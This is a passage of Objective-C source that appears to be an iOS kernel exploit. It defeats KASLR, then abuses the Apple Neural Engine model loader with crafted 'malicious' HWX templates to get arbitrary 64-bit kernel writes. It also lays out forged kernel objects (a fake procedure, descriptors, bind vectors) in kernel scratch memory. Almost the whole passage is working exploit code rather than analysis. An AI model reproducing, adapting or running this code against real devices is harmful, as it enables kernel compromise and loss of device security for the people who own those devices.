    if (!KRWHWXResolveZeroMapLayout(
            _zeroTemplate, _profile->zeroMapCount, &_zeroMapLayout,
            &layoutError)) {
        return [self fail:[NSString stringWithFormat:
            @"zero HWX layout rejected: %@",
            layoutError ?: @"unknown layout failure"]
                         code:10 error:error];
    }
    _zeroMapLayoutReady = YES;
    [self emit:@"KRW model templates verified"];
    return YES;
}

- (BOOL)initializeWithError:(NSError **)error {
    if (self.ready) return YES;
    NSString *machine = SysctlString("hw.machine") ?: @"";
    NSString *build = SysctlString("kern.osversion") ?: @"";
    _profile = KRWTargetProfileFind(machine, build);
    if (!_profile) {
        return [self fail:[NSString stringWithFormat:
            @"unsupported exact target %@/%@", machine, build]
                         code:11 error:error];
    }
    [self emit:[NSString stringWithFormat:@"KRW target: %@",
        KRWTargetProfileName(_profile)]];
    if (![self loadTemplates:error]) return NO;

    NSDictionary<NSString *, id> *binding = CurrentBootBinding();
    NSDictionary<NSString *, id> *cached =
        [NSDictionary dictionaryWithContentsOfURL:self.slideCacheURL];
    uint64_t slide = 0;
    uint64_t base = 0;
    uint64_t imageSize = 0;
    BOOL haveSlide = NO;
    if ([cached[@"schema"] unsignedIntValue] == 1 &&
        [cached[@"machine"] isEqualToString:machine] &&
        [cached[@"build"] isEqualToString:build] &&
        [cached[@"profile"] isEqualToString:KRWTargetProfileName(_profile)] &&
        [cached[@"static_base"] unsignedLongLongValue] ==
            _profile->staticKernelBase &&
        BootBindingMatches(cached, binding)) {
        slide = [cached[@"slide"] unsignedLongLongValue];
        base = [cached[@"runtime_base"] unsignedLongLongValue];
        imageSize = [cached[@"image_size"] unsignedLongLongValue];
        haveSlide = ValidSlideFields(_profile, slide, base, imageSize);
    }
    if (haveSlide) {
        [self emit:@"KASLR cache accepted"];
    } else {
        [self emit:@"KASLR cache miss"];
    }
    if (!haveSlide) {
        const unsigned timeoutSeconds = kKASLRDisclosureTimeoutSeconds;

        NSString *kernelcachePath = self.bundledKernelcachePath;
        BOOL bundled = kernelcachePath.length != 0;
        NSURL *cacheURL = self.kernelcacheCacheURL;
        BOOL preexistingCache = !bundled &&
            [NSFileManager.defaultManager fileExistsAtPath:cacheURL.path];
        if (bundled) {
            [self emit:@"KASLR using bundled exact-build kernelcache"];
        }

        KSLideStatus status = KSLideStatusError;
        KSLideResult result = {0};
        NSString *writableDirectory = self.documentsURL.path;
        for (NSUInteger attempt = 0; attempt < 2; ++attempt) {
            if (!bundled) {
                if (![NSFileManager.defaultManager
                        fileExistsAtPath:cacheURL.path] &&
                    ![self downloadKernelcacheToURL:cacheURL
                                            machine:machine build:build]) {
                    return [self fail:
                        @"could not download the exact-build kernelcache"
                                     code:12 error:error];
                }
                kernelcachePath = cacheURL.path;
                [self emit:preexistingCache ?
                    @"KASLR using cached exact-build kernelcache" :
                    @"KASLR exact-build kernelcache ready"];
            }

            [self emit:[NSString stringWithFormat:
                @"KASLR disclosure starting (profile=%@, timeout=%u seconds)",
                KRWTargetProfileName(_profile), timeoutSeconds]];
            status = kslide_resolve(kernelcachePath.fileSystemRepresentation,
                writableDirectory.fileSystemRepresentation,
                timeoutSeconds, KSLideLogToContext, (__bridge void *)self,
                &result);
            if (status != KSLideStatusKernelcacheUnavailable || bundled ||
                !preexistingCache || attempt != 0) {
                break;
            }
            [self emit:@"KASLR cached kernelcache rejected; downloading a fresh copy"];
            [NSFileManager.defaultManager removeItemAtURL:cacheURL error:nil];
            preexistingCache = NO;
        }

        if (status != KSLideStatusPass) {
            return [self fail:[NSString stringWithFormat:
                @"KASLR disclosure did not pass: %s",
                kslide_last_reason()] code:12 error:error];
        }
        slide = result.slide;
        base = result.runtimeKernelBase;
        imageSize = _profile->imageSize;
        if (result.staticKernelBase != _profile->staticKernelBase) {
            return [self fail:@"KASLR kernelcache base does not match target profile"
                             code:13 error:error];
        }
        if (!ValidSlideFields(_profile, slide, base, imageSize)) {
            return [self fail:@"KASLR disclosure fields fail the target profile"
                             code:13 error:error];
        }
        [self storeSlide:slide base:base imageSize:imageSize machine:machine
                   build:build binding:binding];
        self.slide = slide;
        self.runtimeKernelBase = base;
        [self emit:@"KASLR resolved; preparing kernel access"];
    }

    uint64_t scratch = 0;
    uint64_t staticScratchEnd = 0;
    if (__builtin_add_overflow(_profile->scratchBase, slide, &scratch) ||
        __builtin_add_overflow(_profile->scratchBase, _profile->scratchSize,
                               &staticScratchEnd) ||
        !IsCanonicalKernelAddress(scratch) || _profile->scratchSize < 0x3000) {
        return [self fail:@"scratch address overflow" code:14 error:error];
    }
    uint64_t staticTop = _profile->staticKernelBase + imageSize;
    if (_profile->traceRingBase < _profile->staticKernelBase ||
        _profile->traceRingBase + 0x18000 > staticTop ||
        _profile->scratchBase < _profile->staticKernelBase ||
        staticScratchEnd > staticTop) {
        return [self fail:@"pinned kernel addresses outside measured BootKC"
                         code:15 error:error];
    }

    NSError *transportError = nil;
    if (![_transport startWithError:&transportError]) {
        return [self fail:transportError.localizedDescription
                         code:16 error:error];
    }
    self.slide = slide;
    self.runtimeKernelBase = base;
    self.scratchAddress = scratch;
    self.ready = YES;
    const BOOL isH12 = UsesH12NativeReadCarrier(_profile);
    const BOOL usesComposedExact = UsesComposedExactWrite(_profile);
    if (usesComposedExact && !isH12) {
        // H18 uses its validated zero carrier followed by the unsigned-max
        // carrier. It does not need the direct exact-write scratch graph.
        _exactScratchReady = YES;
        _exactDescriptorVectorNeedsRepair = NO;
    } else {
        // The socket route needs this 82-field graph before its first read.
        // Publish those ordered writes once before carrier activation.
        if (![self prepareExactWriteScratchWithError:error]) {
            self.ready = NO;
            return NO;
        }
    }
    return YES;
}

#pragma mark - Write primitives

- (BOOL)validateAlignedWriteAddress:(uint64_t)address
                              error:(NSError **)error {
    if (!self.ready) return [self fail:@"krw not initialized" code:20 error:error];
    if (!IsCanonicalKernelAddress(address) || (address & 7)) {
        return [self fail:[NSString stringWithFormat:
            @"write address is not canonical/aligned: %@", Hex64(address)]
                         code:21 error:error];
    }
    return YES;
}

- (BOOL)validateMaxWriteAddress:(uint64_t)address error:(NSError **)error {
    uint64_t last = 0;
    if (!self.ready) return [self fail:@"krw not initialized" code:20 error:error];
    if (!IsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, 7ULL, &last) ||
        !IsCanonicalKernelAddress(last)) {
        return [self fail:[NSString stringWithFormat:
            @"max-write address is not a canonical eight-byte window: %@",
            Hex64(address)] code:21 error:error];
    }
    return YES;
}

- (BOOL)expectedFailResult:(KRWModelLoadResult *)result
                        op:(NSString *)op
                     error:(NSError **)error {
    NSNumber *underlying = [result.loadError.userInfo[@"_ANEErrorUnderlyingStatus"]
        isKindOfClass:NSNumber.class]
        ? result.loadError.userInfo[@"_ANEErrorUnderlyingStatus"] : nil;
    NSNumber *stage = [result.loadError.userInfo[@"_ANEErrorLoadStage"]
        isKindOfClass:NSNumber.class]
        ? result.loadError.userInfo[@"_ANEErrorLoadStage"] : nil;
    BOOL expected = result && !result.exceptionRaised && !result.loaded &&
        result.programHandle == 0 && result.loadError &&
        [result.loadError.domain isEqualToString:@"com.apple.appleneuralengine"] &&
        (result.loadError.code == 53 || result.loadError.code == 59) &&
        underlying.unsignedIntValue == 1 && stage.unsignedIntValue == 4;
    if (!expected) {
        return [self fail:[NSString stringWithFormat:
            @"%@ did not reach the pinned post-store failure: loaded=%d handle=%llu error=%@",
            op, result.loaded, result.programHandle,
            result.errorChain ?: @"missing-result"] code:22 error:error];
    }
    return YES;
}

- (BOOL)prepareZeroRedirectScratchWithError:(NSError **)error {
    if (_profile->zeroMapCount != 2 || _zeroRedirectScratchReady) return YES;

    uint64_t procedure = 0;
    uint64_t vector = 0;
    uint64_t descriptor = 0;
    uint64_t scratchEnd = 0;
    if (__builtin_add_overflow(self.scratchAddress,
                               kZeroRedirectProcedureOffset, &procedure) ||
        __builtin_add_overflow(self.scratchAddress,
                               kZeroRedirectVectorOffset, &vector) ||
        __builtin_add_overflow(self.scratchAddress,
                               kZeroRedirectDescriptorOffset, &descriptor) ||
        __builtin_add_overflow(self.scratchAddress, _profile->scratchSize,
                               &scratchEnd) ||
        procedure + 0x110 > vector || vector + 8 > descriptor ||
        descriptor + 0x78 > scratchEnd ||
        descriptor + 0x78 > self.scratchAddress + 0x2710ULL) {
        return [self fail:@"zero redirect exceeds pinned H18 scratch"
                         code:23 error:error];
    }

    typedef struct {
        uint64_t address;
        uint64_t value;
    } ZeroRedirectWrite;
    const ZeroRedirectWrite writes[] = {
        // populateAllIOBinds first snapshots and sorts the bind range at
        // +0xd0/+0xd8/+0xe0.  The redirected object lives in persistent
        // scratch rather than a freshly zeroed allocation, so publish an
        // explicit empty range before the driver sees it.  Without this,
        // 24A94425 followed a stale entry equal to `procedure`, then faulted
        // at descriptor->name (+0x68).
        {procedure + 0xd0, vector},
        {procedure + 0xd8, vector},
        {procedure + 0xe0, vector},
        {procedure + 0x100, vector},
        {procedure + 0x108, vector + sizeof(uint64_t)},
        {procedure + 0x110, vector + sizeof(uint64_t)},
        {vector, descriptor},
        // descriptor+0x32 is the 16-bit resource kind.  Type 10 maps to
        // helper selector zero, which returns without storing through x4.
        {descriptor + 0x30, 10ULL << 16},
    };
    BOOL prepared = YES;
    for (NSUInteger i = 0;
         i < sizeof(writes) / sizeof(writes[0]); ++i) {
        if (![self write64MaxAtAddress:writes[i].address
                                 value:writes[i].value
                                 error:error]) {
            prepared = NO;
            break;
        }
    }
    if (!prepared) return NO;

    _zeroRedirectScratchReady = YES;
    return YES;
}

- (BOOL)zero64AtAddress:(uint64_t)address error:(NSError **)error {
    return [self zero64AtAddress:address loadResult:NULL error:error];
}

- (BOOL)zero64AtAddress:(uint64_t)address
             loadResult:(KRWModelLoadResult * _Nullable * _Nullable)loadResult
                  error:(NSError **)error {
    if (loadResult) *loadResult = nil;
    if (![self validateAlignedWriteAddress:address error:error]) return NO;
    if (_profile->zeroMapCount == 2 &&
        ![self prepareZeroRedirectScratchWithError:error]) return NO;
    if (_zeroTemplate.length != _profile->zeroTemplateSize ||
        !_zeroMapLayoutReady ||
        _zeroMapLayout.pairCount != _profile->zeroMapCount ||
        _profile->zeroMapCount == 0 || _profile->zeroMapCount > 2) {
        return [self fail:@"zero64 template scalar mismatch" code:23 error:error];
    }
    for (uint32_t i = 0; i < _profile->zeroMapCount; ++i) {
        NSUInteger low = _zeroMapLayout.lowMapFileOffsets[i];
        NSUInteger high = _zeroMapLayout.highMapFileOffsets[i];
        if (Read32(_zeroTemplate, low + 0x34) != 0x00080002 ||
            Read32(_zeroTemplate, high + 0x34) != 0x00080001 ||
            Read32(_zeroTemplate, low + 0x64) != 105 ||
            Read32(_zeroTemplate, high + 0x64) != 106 ||
            Read32(_zeroTemplate, low + 0xb8) != 0 ||
            Read32(_zeroTemplate, high + 0xb8) != 0) {
            return [self fail:@"zero64 template scalar mismatch"
                              code:23 error:error];
        }
    }
    if (_profile->zeroMapCount == 2) {
        for (NSUInteger i = 0; i < 2; ++i) {
            NSUInteger descriptor = kH18ZeroDescriptorOffsets[i];
            if (Read32(_zeroTemplate, descriptor + 0x24) != 4 ||
                Read32(_zeroTemplate, descriptor + 0x2c) != 2 ||
                Read32(_zeroTemplate, descriptor + 0x34) != 0x00010004) {
                return [self fail:@"zero64 H18 native descriptor mismatch"
                                  code:23 error:error];
            }
            const NSUInteger low = kH18ZeroRedirectLowMapOffsets[i];
            const NSUInteger high = kH18ZeroRedirectHighMapOffsets[i];
            if (Read32(_zeroTemplate, low + 0x34) != 0x00060001 ||
                Read32(_zeroTemplate, high + 0x34) != 0x00070002 ||
                Read32(_zeroTemplate, low + 0x64) != 103 ||
                Read32(_zeroTemplate, high + 0x64) != 104 ||
                Read32(_zeroTemplate, low + 0x9c) != 0 ||
                Read32(_zeroTemplate, high + 0x9c) != 0 ||
                Read32(_zeroTemplate, low + 0xb8) != 0 ||
                Read32(_zeroTemplate, high + 0xb8) != 0) {
                return [self fail:@"zero64 H18 redirect map mismatch"
                                  code:23 error:error];
            }
        }
    }
    uint64_t encoded = 0;
    if (__builtin_add_overflow(address, 0x80ULL, &encoded)) {
        return [self fail:@"zero64 target overflow" code:24 error:error];
    }
    NSMutableData *model = [_zeroTemplate mutableCopy];
    if (_profile->zeroMapCount == 2) {
        const uint64_t redirect = self.scratchAddress +
            kZeroRedirectProcedureOffset;
        for (NSUInteger i = 0; i < 2; ++i) {
            Write32(model, kH18ZeroRedirectLowMapOffsets[i] + 0x9c,
                    (uint32_t)redirect);
            Write32(model, kH18ZeroRedirectHighMapOffsets[i] + 0x9c,
                    (uint32_t)(redirect >> 32));
        }
    }
    for (uint32_t i = 0; i < _profile->zeroMapCount; ++i) {
        Write32(model, _zeroMapLayout.lowMapFileOffsets[i] + 0x9c,
                (uint32_t)encoded);
        Write32(model, _zeroMapLayout.highMapFileOffsets[i] + 0x9c,
                (uint32_t)(encoded >> 32));
    }
    KRWModelLoadResult *result = [_transport loadModelData:model
        operation:KRWModelOperationZero error:error];
    if (!result) return [self fail:@"zero64 transport failure" code:25 error:error];
    // The native H12 runtime graph is structurally complete, so the parser
    // returns a live program after processing the malicious PlanarMap pair.
    // Pin that completion shape as tightly as the legacy post-store reject:
    // the exact H12 carrier has eight inputs and one output.
    BOOL h12Completed = _profile->hwxCPUSubtype == 3 &&
        _profile->zeroMapCount == 1 && !result.exceptionRaised &&
        result.loaded && result.programHandle != 0 &&
        result.numInputs == 8 && result.numOutputs == 1 && !result.loadError;
    if (!h12Completed &&
        ![self expectedFailResult:result op:@"zero64" error:error]) return NO;
    if (loadResult) *loadResult = result;
    return YES;
}

- (BOOL)write64MaxAtAddress:(uint64_t)address
                       value:(uint64_t)value
                       error:(NSError **)error {
    return [self write64MaxAtAddress:address value:value loadResult:NULL
                               error:error];
}

- (BOOL)write64MaxAtAddress:(uint64_t)address
                       value:(uint64_t)value
                  loadResult:(KRWModelLoadResult * _Nullable * _Nullable)loadResult
                       error:(NSError **)error {
    if (loadResult) *loadResult = nil;
    if (![self validateMaxWriteAddress:address error:error]) return NO;
    if (_profile->writeLowPlane == 0 || _profile->writeHighPlane == 0) {
        return [self fail:@"write carrier is not pinned for this build"
                         code:26 error:error];
    }
    if (_writeTemplate.length != 81920 ||
        Read32(_writeTemplate, 0x6600) != 0 ||
        Read32(_writeTemplate, 0x6734) != 1 ||
        Read32(_writeTemplate, 0x6638) != 0 ||
        Read32(_writeTemplate, 0x676c) != 0 ||
        Read32(_writeTemplate, kMaxWriteValueLowOffsets[0]) != 0 ||
        Read32(_writeTemplate, kMaxWriteValueLowOffsets[0] + 8) != 0 ||
        Read32(_writeTemplate, 0x512c) != 0x00010004 ||
        Read64(_writeTemplate, 0x5158) != 0xf8) {
        return [self fail:@"write64_max template scalar mismatch" code:26 error:error];
    }
    if (_profile->zeroMapCount == 2) {
        for (NSUInteger i = 1;
             i < sizeof(kMaxWriteValueLowOffsets) /
                 sizeof(kMaxWriteValueLowOffsets[0]);
             ++i) {
            const NSUInteger low = kMaxWriteValueLowOffsets[i];
            if (Read32(_writeTemplate, low) != 0 ||
                Read32(_writeTemplate, low + 8) != 0) {
                return [self fail:@"write64_max H18 scalar mismatch"
                                  code:26 error:error];
            }
        }
    }
    NSMutableData *model = _writeModelScratch;
    if (model == nil) {
        model = [_writeTemplate mutableCopy];
        if (model == nil) {
            return [self fail:@"write model scratch unavailable"
                         code:26 error:error];
        }
        _writeModelScratch = model;
    }
    Write32(model, 0x6600, _profile->writeLowPlane);
    Write32(model, 0x6638, (uint32_t)address);
    Write32(model, 0x6734, _profile->writeHighPlane);
    Write32(model, 0x676c, (uint32_t)(address >> 32));
    const NSUInteger valueOffset = kMaxWriteValueLowOffsets[0];
    Write32(model, valueOffset, (uint32_t)value);
    Write32(model, valueOffset + 8, (uint32_t)(value >> 32));
    Write64(model, 0x5158, 0);
    KRWModelLoadResult *result = [_transport loadModelData:model
        operation:KRWModelOperationMaximum
        error:error];
    if (!result) return [self fail:@"write64_max transport failure" code:27 error:error];
    BOOL h18Completed = _profile->zeroMapCount == 2 &&
        !result.exceptionRaised && result.loaded && result.programHandle != 0 &&
        result.numInputs == 7 && result.numOutputs == 1;
    if (!h18Completed &&
        ![self expectedFailResult:result op:@"write64_max" error:error]) return NO;
    if (loadResult) *loadResult = result;
    return YES;
}

- (BOOL)composedWrite64AtAddress:(uint64_t)address
                            value:(uint64_t)value
                            error:(NSError **)error {
    return [self composedWrite64AtAddress:address value:value
                            zeroLoadResult:NULL maxLoadResult:NULL
                                     error:error];
}

- (BOOL)composedWrite64AtAddress:(uint64_t)address
                            value:(uint64_t)value
                   zeroLoadResult:(KRWModelLoadResult * _Nullable * _Nullable)zeroLoadResult
                    maxLoadResult:(KRWModelLoadResult * _Nullable * _Nullable)maxLoadResult
                            error:(NSError **)error {
    if (zeroLoadResult) *zeroLoadResult = nil;
    if (maxLoadResult) *maxLoadResult = nil;
    if (![self validateAlignedWriteAddress:address error:error]) return NO;
    if (![self zero64AtAddress:address loadResult:zeroLoadResult
                         error:error]) return NO;
    if (value == 0) return YES;
    if (![self write64MaxAtAddress:address value:value
                        loadResult:maxLoadResult error:error]) return NO;
    return YES;
}

#pragma mark - Exact write context

- (BOOL)prepareExactWriteScratchWithError:(NSError **)error {
    _exactScratchReady = NO;
    _exactDescriptorVectorNeedsRepair = YES;
    // The exact-write descriptor vector overlaps the read graph's aux and
    // envelope slots. Rebuild the read graph if this path is used later.
    _readContextReady = NO;
    uint64_t scratchEnd = 0;
    uint64_t exactEnd = 0;
    uint64_t traceCounter = 0;
    uint64_t descriptorVectorStart = 0;
    uint64_t descriptorVectorEnd = 0;
    uint64_t bindSentinelVectorStart = 0;
    uint64_t bindSentinelVectorEnd = 0;
    uint64_t bindSentinelDescriptor = 0;
    uint64_t bindSentinelMetadata = 0;
    uint64_t bindSentinelMetadataEnd = 0;
    if (__builtin_add_overflow(self.scratchAddress, _profile->scratchSize,
                               &scratchEnd) ||
        __builtin_add_overflow(self.scratchAddress, kExactScratchEndOffset,
                               &exactEnd) ||
        __builtin_add_overflow(self.scratchAddress,
                               kExactDescriptorVectorOffset,
                               &descriptorVectorStart) ||
        __builtin_add_overflow(descriptorVectorStart,
                               kExactBindVectorCapacity * sizeof(uint64_t),
                               &descriptorVectorEnd) ||
        __builtin_add_overflow(self.scratchAddress,
                               kExactBindSentinelVectorOffset,
                               &bindSentinelVectorStart) ||
        __builtin_add_overflow(bindSentinelVectorStart,
                               kExactBindVectorCapacity * sizeof(uint64_t),
                               &bindSentinelVectorEnd) ||
        __builtin_add_overflow(self.scratchAddress,
                               kExactBindSentinelDescriptorOffset,
                               &bindSentinelDescriptor) ||
        __builtin_add_overflow(self.scratchAddress,
                               kExactBindSentinelMetadataOffset,
                               &bindSentinelMetadata) ||
        __builtin_add_overflow(bindSentinelMetadata, 0x58,
                               &bindSentinelMetadataEnd) ||
        __builtin_add_overflow(_profile->traceRingCounter, self.slide,
                               &traceCounter) ||
        exactEnd > scratchEnd ||
        descriptorVectorStart < self.scratchAddress ||
        descriptorVectorEnd > scratchEnd ||
        bindSentinelVectorStart < self.scratchAddress ||
        bindSentinelVectorEnd > bindSentinelDescriptor ||
        bindSentinelDescriptor + 0x78 > bindSentinelMetadata ||
        bindSentinelMetadataEnd >
            self.scratchAddress + kExactFakeProcedureOffset ||
        !IsCanonicalKernelAddress(traceCounter)) {
        return [self fail:@"exact-write graph exceeds pinned writable scratch"
                         code:28 error:error];
    }

    const uint64_t base = self.scratchAddress;
    const uint64_t context = base + kExactFakeContextOffset;
    const uint64_t stateVector = base + kExactStateVectorOffset;
    const uint64_t state = base + kExactStateOffset;
    const uint64_t procedure = base + kExactFakeProcedureOffset;
    const uint64_t descriptorVector = descriptorVectorStart;
    const uint64_t descriptor = base + kExactDescriptorOffset;
    const uint64_t bindDescriptorVector = bindSentinelVectorStart;
    const uint64_t bindDescriptor = bindSentinelDescriptor;
    const uint64_t bindMetadata = bindSentinelMetadata;
    const uint64_t metadataVector = base + kExactMetadataVectorOffset;
    const uint64_t metadata = base + kExactMetadataOffset;
    const uint64_t triples = base + kExactTriplesOffset;
    const uint64_t logVector = base + kExactLogVectorOffset;
    const uint64_t logBuffer = base + kExactLogBufferOffset;
    const uint64_t logRecordCapacity = 1;
    const uint64_t logBufferEnd =
        logBuffer + logRecordCapacity * kExactLogRecordSize;
    const BOOL h12NaturalZero = UsesH12NativeReadCarrier(_profile);

    typedef struct {
        uint64_t address;
        uint64_t value;
    } ExactScratchWrite;
    ExactScratchWrite writes[1056] = {0};
    NSUInteger count = 0;
#define EXACT_SCRATCH_WRITE(a, v) \
    do { writes[count++] = (ExactScratchWrite){(a), (v)}; } while (0)
    EXACT_SCRATCH_WRITE(context + 0xa0, stateVector);
    EXACT_SCRATCH_WRITE(context + 0xa8,
                        stateVector + kExactStateCount * sizeof(uint64_t));
    // traverseAllProcedureAndOperationGraphs appends one owned state pointer
    // at the current end before it invokes either bind parser.  Reserve slot
    // 9 for that append while slots 0..8 retain private parser caches.
    EXACT_SCRATCH_WRITE(context + 0xb0,
                        stateVector +
                            (kExactStateCount + 1) * sizeof(uint64_t));
    // populateBindIO validates plane-name spans against this client-program
    // window before it formats an error.  Keep the forged packed name/kind
    // value (0x20000) inside a small, non-wrapping interval.
    EXACT_SCRATCH_WRITE(context + 0x18, 0);
    EXACT_SCRATCH_WRITE(context + 0xd8, 1);
// The caller reuses one cache per procedure across multiple variants, while
// rebuilding the input/output record vectors for every variant.  If the first
// variant publishes its current append index, a later nine-record builder can
// inherit index 9 and hit the strict index < count guard.  Pre-publish index 0
// for all three cached indices instead: every fresh builder owns record 0, and
// the caller can safely reuse that stable selection across variants.
    for (NSUInteger i = 0; i < kExactStateCount; ++i) {
        const uint64_t laneState = state + i * kExactStateStride;
        EXACT_SCRATCH_WRITE(stateVector + i * sizeof(uint64_t), laneState);
        // byte +0 is the published/valid bit; cached input indices at +4/+8
        // and the cached output index at +0xc remain zero.
        EXACT_SCRATCH_WRITE(laneState, 1);
        EXACT_SCRATCH_WRITE(laneState + 8, 0);
    }

    EXACT_SCRATCH_WRITE(procedure, 0);
    EXACT_SCRATCH_WRITE(procedure + 0x40, logVector);
    EXACT_SCRATCH_WRITE(procedure + 0x50, triples);
    EXACT_SCRATCH_WRITE(procedure + 0x58, triples + 0x18);
    // Keep the parser dormant while this graph is assembled.  The exact-write
    // controls publish the single live bind only after every pointer is ready.
    EXACT_SCRATCH_WRITE(procedure + 0xa0, 0);
    EXACT_SCRATCH_WRITE(procedure + 0xa8, 0);
    EXACT_SCRATCH_WRITE(procedure + 0xb0, 0);
    EXACT_SCRATCH_WRITE(procedure + 0xb8, 0);
    EXACT_SCRATCH_WRITE(procedure + 0xc0, 0);
    // The caller iterates [procedure+0x100,+0x108) and writes through the
    // matching one-slot +0x118 range.  Keep this vector at exactly one entry;
    // the larger parser-driven span is installed independently at +0x160.
    EXACT_SCRATCH_WRITE(procedure + 0x100, descriptorVector);
    EXACT_SCRATCH_WRITE(procedure + 0x108, descriptorVector + 8);
    // The exact-write controls replace +0x118/+0x120 with the requested output
    // interval before the fake procedure is ever consumed.
    EXACT_SCRATCH_WRITE(procedure + 0x130, metadataVector);
    EXACT_SCRATCH_WRITE(procedure + 0x138, metadataVector + 8);
    EXACT_SCRATCH_WRITE(procedure + 0x148, 0);
    EXACT_SCRATCH_WRITE(procedure + 0x150, 0);
    EXACT_SCRATCH_WRITE(procedure + 0x1f0, 0);

    EXACT_SCRATCH_WRITE(descriptorVector, descriptor);
    // descriptor+0x32 is the 16-bit kind.  Kind 2 maps to helper type 9.
    EXACT_SCRATCH_WRITE(descriptor + 0x30, 2ULL << 16);
    EXACT_SCRATCH_WRITE(descriptor + 0x38, 0);
    EXACT_SCRATCH_WRITE(descriptor + 0x48, 0);
    EXACT_SCRATCH_WRITE(descriptor + 0x60, 0);
    // The second exact-write control initializes descriptor+0x70 to the value.
    EXACT_SCRATCH_WRITE(metadataVector, metadata);
    // Preserve the original exact-output metadata type.  H18's type-10 bind
    // sentinel lives in an independent descriptor/metadata pair below.
    EXACT_SCRATCH_WRITE(metadata + 0x08, 0);
    EXACT_SCRATCH_WRITE(metadata + 0x48, 0);
    EXACT_SCRATCH_WRITE(metadata + 0x50, 0);
    EXACT_SCRATCH_WRITE(triples, 0);
    EXACT_SCRATCH_WRITE(triples + 8, 0);
    EXACT_SCRATCH_WRITE(triples + 0x10, 0);
    // d395a8 treats +0x08/+0x10/+0x18 as begin/current/end.  Point begin at
    // the post-record cursor: after the single observed append, current equals
    // begin and d39d10 takes its empty-vector fast path.
    EXACT_SCRATCH_WRITE(logVector + 0x08, logBufferEnd);
    // The final exact-write control initializes current (+0x10) to logBuffer.
    EXACT_SCRATCH_WRITE(logVector + 0x18, logBufferEnd);
    // The vector is followed by an unordered-map header.  These fields must
    // not inherit scratch contents even though the empty fast path skips use.
    EXACT_SCRATCH_WRITE(logVector + 0x20, 0);
    EXACT_SCRATCH_WRITE(logVector + 0x28, 0);
    EXACT_SCRATCH_WRITE(logVector + 0x30, 0);
    EXACT_SCRATCH_WRITE(logVector + 0x38, 0);
    EXACT_SCRATCH_WRITE(logVector + 0x40, 0);
    EXACT_SCRATCH_WRITE(logVector + 0x48, 0x3f800000ULL);
    if (_profile->exactBindVectorOffset != 0) {
        for (NSUInteger i = 1; i < kExactBindVectorCapacity; ++i) {
            EXACT_SCRATCH_WRITE(descriptorVector + i * sizeof(uint64_t),
                                descriptor);
        }
        for (NSUInteger i = 0; i < kExactBindVectorCapacity; ++i) {
            EXACT_SCRATCH_WRITE(
                bindDescriptorVector + i * sizeof(uint64_t), bindDescriptor);
        }
        EXACT_SCRATCH_WRITE(procedure + _profile->exactBindVectorOffset,
                            bindDescriptorVector);
        EXACT_SCRATCH_WRITE(procedure + _profile->exactBindVectorOffset + 8,
                            bindDescriptorVector +
                                kExactBindVectorCapacity * sizeof(uint64_t));
        EXACT_SCRATCH_WRITE(bindDescriptor + 0x30, 2ULL << 16);
        EXACT_SCRATCH_WRITE(bindDescriptor + 0x38, 0);
        EXACT_SCRATCH_WRITE(bindDescriptor + 0x48, bindMetadata);
        EXACT_SCRATCH_WRITE(bindDescriptor + 0x60, 0);
        // The exact-write controls mirror the value at +0x70 before launch.
        EXACT_SCRATCH_WRITE(bindDescriptor + 0x70, 0);
        // Type 10 takes H18's bounded skip route.  Type 9 enters a distinct
        // helper and must remain exclusive to the exact-output descriptor.
        EXACT_SCRATCH_WRITE(bindMetadata + 0x08, 10);
        EXACT_SCRATCH_WRITE(bindMetadata + 0x48, 0);
        EXACT_SCRATCH_WRITE(bindMetadata + 0x50, 0);
    }
    EXACT_SCRATCH_WRITE(context + 0x28, 0x40000);
#undef EXACT_SCRATCH_WRITE

    NSCAssert(count <= sizeof(writes) / sizeof(writes[0]),
              @"exact scratch write table overflow");
    NSCAssert(kExactStateVectorOffset +
                      (kExactStateCount + 1) * sizeof(uint64_t) <=
                  kExactStateVectorEndOffset &&
                  kExactStateRecordCount == kExactStateCount &&
                  kExactStateOffset >= 0x700 &&
                  kExactStateOffset +
                          kExactStateRecordCount * kExactStateStride <=
                      kScratchChildAOffset,
              @"exact state vector/cache packing is outside protected gaps");
    NSCAssert(kExactDescriptorVectorOffset >= kScratchAuxOffset + 0xb0 &&
                  kExactDescriptorVectorOffset +
                          kExactBindVectorCapacity * sizeof(uint64_t) <=
                      kExactFakeProcedureOffset &&
                  kExactBindSentinelMetadataOffset + 0x58 <=
                      kExactLogVectorOffset &&
                  kExactLogVectorOffset + 0x50 <=
                      kExactLogBufferOffset &&
                  kExactLogBufferOffset + kExactLogRecordSize <=
                      kExactFakeProcedureOffset &&
                  kExactTriplesOffset + 0x18 <= kExactScratchEndOffset &&
                  (kReversibleScratchOffset & 7) == 0 &&
                  kReadEnvelopeOffset + sizeof(uint64_t) <=
                      kReversibleScratchOffset &&
                  kReversibleScratchOffset + kReversibleScratchSpan <=
                      kExactBindSentinelVectorOffset &&
                  kExactBindSentinelVectorOffset +
                          kExactBindVectorCapacity * sizeof(uint64_t) <=
                      kExactBindSentinelDescriptorOffset &&
                  kExactBindSentinelDescriptorOffset + 0x78 <=
                      kExactBindSentinelMetadataOffset &&
                  kExactBindSentinelMetadataOffset + 0x58 <=
                      kExactFakeProcedureOffset,
              @"exact descriptor/graph packing is outside protected scratch");
    NSCAssert(kReadAuxLinkOffset == kExactDescriptorVectorOffset &&
                  kReadEnvelopeOffset ==
                      kExactDescriptorVectorOffset + sizeof(uint64_t) &&
                  kReadEnvelopeOffset + sizeof(uint64_t) ==
                      kExactDescriptorVectorOffset +
                          kExactBindVectorCapacity * sizeof(uint64_t),
              @"read repair slots are outside the exact descriptor vector");
    // Keep trace traffic bounded even when scratch is now outside the ring.
    // H12's linker-padding scratch does not overlap that trace and its native
    // zero graph is transient, so do not touch the unrelated counter here.
    if (!h12NaturalZero &&
        ![self zero64AtAddress:traceCounter error:error]) return NO;
    for (NSUInteger i = 0; i < count; ++i) {
        // The exact H12 scratch is loader-zeroed anonymous padding. Preserve
        // every required zero instead of invoking the successful native zero
        // graph, which later republishes parser residue. Values 1 and 10 are
        // below that residue, so seed them with the monotonic carrier directly
        // from loader zero; pointer-sized and larger fields remain safe under
        // the normal zero+max composition.
        BOOL fieldWritten = YES;
        if (!h12NaturalZero || writes[i].value != 0) {
            BOOL smallH12Scalar = h12NaturalZero &&
                (writes[i].value == 1 || writes[i].value == 10);
            fieldWritten = smallH12Scalar ?
                [self write64MaxAtAddress:writes[i].address
                                    value:writes[i].value error:error] :
                [self composedWrite64AtAddress:writes[i].address
                                          value:writes[i].value error:error];
        }
        if (!fieldWritten) return NO;
    }
    _exactScratchReady = YES;
